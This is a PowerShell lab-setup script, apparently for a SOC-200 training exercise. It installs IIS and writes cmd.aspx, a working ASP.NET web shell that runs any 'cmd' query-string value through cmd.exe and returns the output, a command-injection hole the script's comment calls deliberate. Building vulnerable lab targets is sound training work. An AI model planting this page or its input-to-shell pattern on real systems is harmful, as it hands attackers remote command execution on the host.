# Ejecutar en soc200-win: instala IIS + ASP.NET y publica cmd.aspx de laboratorio (command injection deliberada).
$ErrorActionPreference = 'Stop'
Install-WindowsFeature Web-Server, Web-Asp-Net45, Web-Mgmt-Tools -IncludeManagementTools | Out-Null
$page = @'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
  string cmd = Request.QueryString["cmd"];
  if (!string.IsNullOrEmpty(cmd)) {
    ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
    psi.RedirectStandardOutput = true; psi.UseShellExecute = false; psi.CreateNoWindow = true;
    Process p = Process.Start(psi);
    string output = p.StandardOutput.ReadToEnd(); p.WaitForExit();
    Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
  }
}
</script>
<html><body><h1>SOC-200 Lab - IIS Diagnostic</h1></body></html>
'@
Set-Content 'C:\inetpub\wwwroot\cmd.aspx' $page -Encoding UTF8
Start-Service W3SVC
Write-Output "OK IIS + C:\inetpub\wwwroot\cmd.aspx"
